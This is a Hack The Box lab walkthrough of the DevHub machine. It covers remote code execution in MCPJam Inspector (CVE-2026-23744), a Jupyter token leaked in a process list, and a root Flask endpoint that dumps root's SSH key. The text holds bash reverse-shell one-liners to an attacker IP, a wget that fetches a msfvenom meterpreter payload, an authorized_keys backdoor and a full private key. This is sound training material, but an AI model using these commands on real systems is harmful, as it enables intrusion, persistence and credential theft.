---
title: DevHub Walkthrough - HTB Medium | MCPJam Inspector RCE & Root SSH Key Dump
description: Complete walkthrough of DevHub from Hack The Box. Exploiting an exposed MCPJam Inspector instance vulnerable to CVE-2026-23744 to gain remote code execution and a shell as mcp-dev, pivoting to analyst through a Jupyter token leaked in a process command line, and escalating to root by abusing a root-owned Flask server on localhost that dumps root's private SSH key.
author: dua2z3rr
date: 2026-12-19 1:00:00
categories:
  - Machines
  - HackTheBox
tags:
  - web-application
  - vulnerability-assessment
  - custom-applications
  - software-and-os-exploitation
  - security-tools
  - authentication
  - remote-code-execution
  - clear-text-credentials
  - information-disclosure
  - code-execution
  - misconfiguration
  - weak-permissions
  - sensitive-data-exposure
  - command-execution
  - python
  - bash
  - ssh
  - nginx
  - nodejs
  - web-api
  - jupyter-notebook
  - linux
  - api
  - reconnaissance
  - system-exploitation
  - tunneling
  - port-forwarding
  - api-abuse
  - privilege-abuse
image: /assets/img/devhub/devhub-resized.png
---

## Overview

DevHub is a medium-difficulty Linux machine that exposes an MCPJam Inspector instance on port 6274. The version in use is vulnerable to CVE-2026-23744, which allows remote code execution and gives us a shell as the `mcp-dev` user. From there, a local Jupyter instance leaks its access token in the process command line, letting us pivot to the `analyst` user and read the user flag. Finally, a root-owned Flask server listening on localhost can be coaxed into dumping root's private SSH key through a crafted request, giving us full root access.

---

## External Enumeration

### Nmap

The usual nmap scan:

```shell
ports=$(nmap -p- --min-rate=1000 -T4 devhub.htb 2>/dev/null | grep '^[0-9]' | cut -d '/' -f1 | paste -sd ',' -);  nmap -vv -p"$ports" -sC -sV devhub.htb -oX devhub.xml

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 35782e790d8713052f538ee73c55b64c (ECDSA)
|   256 dd568ebcdab8383e9acd0b74ee5385f8 (ED25519)
80/tcp   open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: DevHub - Internal Development Platform
| http-methods:
|_  Supported Methods: GET HEAD
6274/tcp open  unknown syn-ack ttl 63
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     access-control-allow-credentials: true
|     content-type: text/html; charset=utf-8
|     <!doctype html>
|     <html lang="en">
|     <head>
|     <link rel="icon" type="image/svg+xml" href="/mcp_jam.svg" />
|     <title>MCPJam Inspector</title>
|     </head>
|     <body>
|     <div id="root"></div>
|     </body>
|     </html>
|   HTTPOptions, RTSPRequest:
|     HTTP/1.1 204 No Content
|     access-control-allow-credentials: true
|     access-control-allow-methods: GET,HEAD,PUT,POST,DELETE,PATCH

<SNIP>

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Key findings:**
- `22/tcp` SSH, OpenSSH 8.9p1 (Ubuntu).
- `80/tcp` HTTP, nginx 1.18.0, page title "DevHub - Internal Development Platform".
- `6274/tcp` unknown service whose fingerprint reveals the MCPJam Inspector web UI.

Port 6274 is the default port for the MCP Inspector, but let's confirm that first.

### Web Server (Port 80)

The website on port 80 confirms it.

![port 80](assets/img/devhub/port_80.png)

### MCP Inspector (Port 6274)

Let's visit the MCP Inspector in the browser.

![mcp inspector home page](assets/img/devhub/mcp_home_page.png)

On the settings page, the MCPJam version is disclosed.

![version_disclosure](assets/img/devhub/version_disclosure.png)

This version is vulnerable to CVE-2026-23744. Here is the [security advisory](https://github.com/advisories/GHSA-232v-j27c-5pp6).

---

## Initial Access

### CVE-2026-23744

I wrote my own exploit, which you can find [on my GitHub](https://github.com/dua2z3rr/CVE-2026-23744-PoC). My exploit supports both single-command execution and direct reverse shells. The section below was done with an older version of my exploit. This whole process can be condensed into `python3 CVE-2026-23744.py -u http://10.129.245.216:6274/ -c 'bash -c "bash -i >& /dev/tcp/10.10.14.250/4444 0>&1"'`.

### Delivering the Payload

First, I generate my payload and transfer it to the target.

```shell
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=10.10.14.250 LPORT=9001 -f elf -o revshell
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 1121480 bytes
Final size of elf file: 1121480 bytes
Saved as: revshell

python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

Let's transfer it to the target by having it download the file through the RCE.

```shell
python3 CVE-2026-23744.py -u http://10.129.245.216:6274/ -c 'wget http://10.10.14.250:8000/revshell -O /tmp/revshell'
Namespace(mode=None, url='http://10.129.245.216:6274/', command='wget http://10.10.14.250:8000/revshell -O /tmp/revshell', shell=None)
[*] Checking if the target is reachable...
[+] Successfully connected to the target.
[*] Executing the command...
{'serverConfig': {'command': 'wget', 'args': ['http://10.10.14.250:8000/revshell', '-O', '/tmp/revshell'], 'env': {}}, 'serverId': 'B7Eo_mFvbPlQ63S6Vhlf'}
[-] There was an error in yout payload. Here's the server's response content:
b'{"success":false,"error":"Connection failed for server B7Eo_mFvbPlQ63S6Vhlf: MCP error -32000: Connection closed","details":"MCP error -32000: Connection closed"}'
```

We know the download succeeded because the request reaches our Python server.

```shell
10.129.245.216 - - [19/Dec/2026 17:25:07] "GET /revshell HTTP/1.1" 200 -
```

Let's give it execute permissions.

```shell
python3 CVE-2026-23744.py -u http://10.129.245.216:6274/ -c 'chmod 777 /tmp/revshell'
Namespace(mode=None, url='http://10.129.245.216:6274/', command='chmod 777 /tmp/revshell', shell=None)
[*] Checking if the target is reachable...
[+] Successfully connected to the target.
[*] Executing the command...
{'serverConfig': {'command': 'chmod', 'args': ['777', '/tmp/revshell'], 'env': {}}, 'serverId': 'e7589QfsZJr6YSTn11tE'}
[-] There was an error in yout payload. Here's the server's response content:
b'{"success":false,"error":"Connection failed for server e7589QfsZJr6YSTn11tE: MCP error -32000: Connection closed","details":"MCP error -32000: Connection closed"}'
```

### Reverse Shell and SSH Access

Let's open the listener in msfconsole.

```shell
msf > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > options

Payload options (generic/shell_reverse_tcp):

  Name   Current Setting  Required  Description
  ----   ---------------  --------  -----------
  LHOST                   yes       The listen address (an interface may be specified)
  LPORT  4444             yes       The listen port


Exploit target:

  Id  Name
  --  ----
  0   Wildcard Target


View the full module info with the info, or info -d command.

msf exploit(multi/handler) > set lport 9001
lport => 9001
msf exploit(multi/handler) > set lhost tun0
lhost => 10.10.14.250
msf exploit(multi/handler) > set payload linux/x86/meterpreter/reverse_tcp
payload => linux/x86/meterpreter/reverse_tcp
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.14.250:9001
```

As soon as we get the shell, we need to quickly edit the file `/home/mcp-dev/.ssh/authorized_keys` (the user we land as) in order to get a shell over SSH.

First I grab my public SSH key and write it into the file using Metasploit's `edit` command.

```shell
meterpreter > edit /home/mcp-dev/.ssh/authorized_keys

meterpreter > cat /home/mcp-dev/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPzlGvqv6Uj+xxRs49qs2upf1XY+QCYxGBTeQyxn8Ljc root@exegol-main
```

Now we can log in over SSH. I could have done this from the very beginning, but I hadn't realized it. Well, this method is useful in case there is no SSH on the machine.

```shell
dua2z3rr@unturned:~/.ssh$ ssh mcp-dev@10.129.245.216
Enter passphrase for key '/home/dua2z3rr/.ssh/id_ed25519':
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-179-generic x86_64)

* Documentation:  https://help.ubuntu.com
* Management:     https://landscape.canonical.com
* Support:        https://ubuntu.com/pro

System information as of Sat Dec 19 05:32:09 PM UTC 2026

 System load:           0.0
 Usage of /:            76.8% of 9.50GB
 Memory usage:          15%
 Swap usage:            0%
 Processes:             227
 Users logged in:       1
 IPv4 address for eth0: 10.129.245.216
 IPv6 address for eth0: dead:beef::a0de:adff:fe90:30

Last login: Sat Dec 19 17:32:10 2026 from 10.10.14.250
mcp-dev@devhub:~$
```

Unfortunately, we don't have the user flag yet.

---

## Lateral Movement

### Enumerating Localhost Services with linPEAS

After transferring linPEAS, I see that there are two services bound to localhost only: port 5000 and port 8888. Port 8888 looks like a custom Jupyter instance, and in the Jupyter process command line we find the token used to access it.

```shell
manalyst     1078  0.0  2.4 182532 96580 ?        Ss   Dec19   0:06 /home/analyst/jupyter-env/bin/python3 /home/analyst/jupyter-env/bin/jupyter-lab --ip=127.0.0.1 --port=8888 --no-browser --notebook-dir=/home/analyst/notebooks --ServerApp.token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7 --ServerApp.password= --ServerApp.allow_origin= --ServerApp.disable_check_xsrf=False
```

### Jupyter Token in the Process Command Line

Now let's log in with the token, after setting up local port forwarding over SSH: `ssh mcp-dev@devhub.htb -L 8888:127.0.0.1:8888 -L 5000:127.0.0.1:5000`.

![jupyter login](assets/img/devhub/jupyter_login.png)

We use the token to log in. Then we can simply start a terminal in the home directory and read the user flag.

![jupyter terminal](assets/img/devhub/jupyter_terminal.png)

And that gives us the user flag.

![user flag obtained](assets/img/devhub/user_flag.png)

**User flag obtained.**

---

## Privilege Escalation

### The Root Flask Server on Port 5000

The other localhost process, on port 5000, is run by root instead. As before, we can look at its command line.

```shell
root        1085  0.0  0.7  37376 28696 ?        Ss   Dec19   0:18 /home/manalyst/jupyter-env/bin/python3 /opt/opsmcp/server.py
```

Reading the source code, I see it is a very simple Flask server that requires a well-crafted request to obtain root's SSH key. I won't show the Python source code here because it is very self-explanatory. This is the final request to send, with its response in the following code block.

```http
POST /tools/call HTTP/1.1
Host: localhost:5000
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Cookie: session=qaRehLJXowQnc2SiTdqce2iGdmi53Az0m5cRj5l7zVY
Content-Length: 86
X-API-Key: opsmcp_secret_key_4f5a6b7c8d9e0f1a
Connection: keep-alive
Content-Type: application/json

{
"name": "ops._admin_dump",
"arguments": {
	"target": "ssh_keys",
	"confirm":true
	}
}
```

### Dumping the Root SSH Key

Response:

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.6 Python/3.10.12
Date: Sun, 20 Dec 2026 15:30:54 GMT
Content-Type: application/json
Content-Length: 1919
Connection: close

{"note":"Emergency recovery key dump","root_private_key":"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn\nNhAAAAAwEAAQAAAQEAwWHw4Iv8yDwyqOacO5uB2OFr/RaD1TF192ptgJXu0vj5STypOUH9\nG/jqltqP312IONAX9LwvTne81E4h+hi2xdjwgvh27iE4AvCQolR8S0GWHwHQjjXVQ5/dHX\n8MA96Qabow623zQe5D6PUAsFj6aWP5fDceIziAxkLIMgpsE6I0bWOKaGmgEG0rW1I/mw8z\n6HmooVORQsQoTaVUhnUmRJRcLpQEu94hzb+0kQ0ObKikcDTnit1kQ/7ZUOoyGhUgEwVk/n\nGhm2D96OW/JLpMIowwDxnka+3l9u5Aj55Y9fWN9aGld5pVvcoPRZ7twODIbXNSjzWsLQRQ\n7l8/a2M+aQAAA8BGnYWeRp2FngAAAAdzc2gtcnNhAAABAQDBYfDgi/zIPDKo5pw7m4HY4W\nv9FoPVMXX3am2Ale7S+PlJPKk5Qf0b+OqW2o/fXYg40Bf0vC9Od7zUTiH6GLbF2PCC+Hbu\nITgC8JCiVHxLQZYfAdCONdVDn90dfwwD3pBpujDrbfNB7kPo9QCwWPppY/l8Nx4jOIDGQs\ngyCmwTojRtY4poaaAQbStbUj+bDzPoeaihU5FCxChNpVSGdSZElFwulAS73iHNv7SRDQ5s\nqKRwNOeK3WRD/tlQ6jIaFSATBWT+caGbYP3o5b8kukwijDAPGeRr7eX27kCPnlj19Y31oa\nV3mlW9yg9Fnu3A4Mhtc1KPNawtBFDuXz9rYz5pAAAAAwEAAQAAAQAjgZkZkXpjRXJDwrvS\n0fWgXZtXR8gC3+b5+4eJgX3tLJuQz9t+UNhpR2XDNvQNnf3B+Ks9W0QQUznPfV0Nr3X3k6\nJtWbN0e5LuLz9PHtYHd05Z+RpS0h2LIhIWNVp+Z2H6l54dy/1LELVVU47B0kSAD0Qig3g8\nHUa/oEljrrgzTlYflRHhkHQblmd9ZaClUoxIDh0zf2Esmp3nIRBm4J1OX5UQPiPEa7/LkB\ndcQr1K4Z1pbZglc5wPUJZCv8MtVPvW9rCgERl9Sl4bKevsgS4mMMUvVxNdqyasYqNAXi/L\nCvk9YYP9PS4q1dfCYMIvsJJNyoBtUiCJwqW2ba6hs1vVAAAAgDEPkj6UOdX1B872cHrja2\nnkahzlja7GZw3G2+hsib4kH/G1nwQs9RRtnzqf/mrXeEhxB27ZN+QE39e7yTC3r6f84mSn\nMz/gS3Czh6DtP+S18jV4xCeac/SoLuxgLvPZ3xnHWvPO6HePQzyVlVk/MBfp+yPrCpIiHK\nMtVMaeJXFYAAAAgQDSlTQAPhkFhsswOcohRO+1hd/4xdD9UECem1ytsb5/on47/GEWvtQI\noocmAAMvEYlOvs8GXeYkMBAwi5VCjLunNBCmuRMjTEgE7lqgdhfkK0Lx/a4BWnYaki+xbk\nJt9XB5f2NlmnT4A5QqiO+qPYA2i1iF9CSv5ypxqHFChgMZNwAAAIEA6xcR6lBjwgtKuzRQ\nnI+f8DFRxcdfKY1gs0BmfS0RRxwDzIEwJHYafyHnq/CKBTDPCYyn/VI+mF64hhtjUbDgAr\nC8X6q/4LJecp3piSHgv6yXhpzkxtz+Q/JSXPFf/9NAgVFQtUjrrnGZbP9kNySaX6q6/npK\nlFORwv9PYfxftV8AAAALcm9vdEBkZXZodWI=\n-----END OPENSSH PRIVATE KEY-----\n","target":"ssh_keys"}
```

### Root Access

With the private key we log in as root and obtain the root flag.

```shell
[Dec 20, 2026 - 16:32:05 (CET)] exegol-main devhub # ssh root@devhub.htb -i key
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-179-generic x86_64)

<SNIP>

Last login: Sun Dec 20 15:32:08 2026 from 10.10.14.250
root@devhub:~# cd
root@devhub:~# ls
root.txt  snap
```

**Root flag obtained.** Box completed.

---

## Reflections

### Main Mistake

In my exploit, at first I had `command.split(' ')` instead of `shlex.split(command)`, and it broke classic reverse shell payloads like `python3 CVE-2026-23744.py -u http://10.129.245.216:6274/ -c 'bash -c "bash -i >& /dev/tcp/10.10.14.250/4444 0>&1"'`.

### Alternative Approaches

linPEAS flagged kernel exploits that might have worked, but I stuck to the path intended for the box.

### Open Question

On this box MCPJam Inspector was only interesting because it was exposed and vulnerable to RCE. Setting the vulnerability aside, in which contexts does MCPJam actually shine as a tool?

---

**Completed this box? Did you spot the Jupyter token in the process list right away, or did it take a second linPEAS pass?** Leave a comment down below!
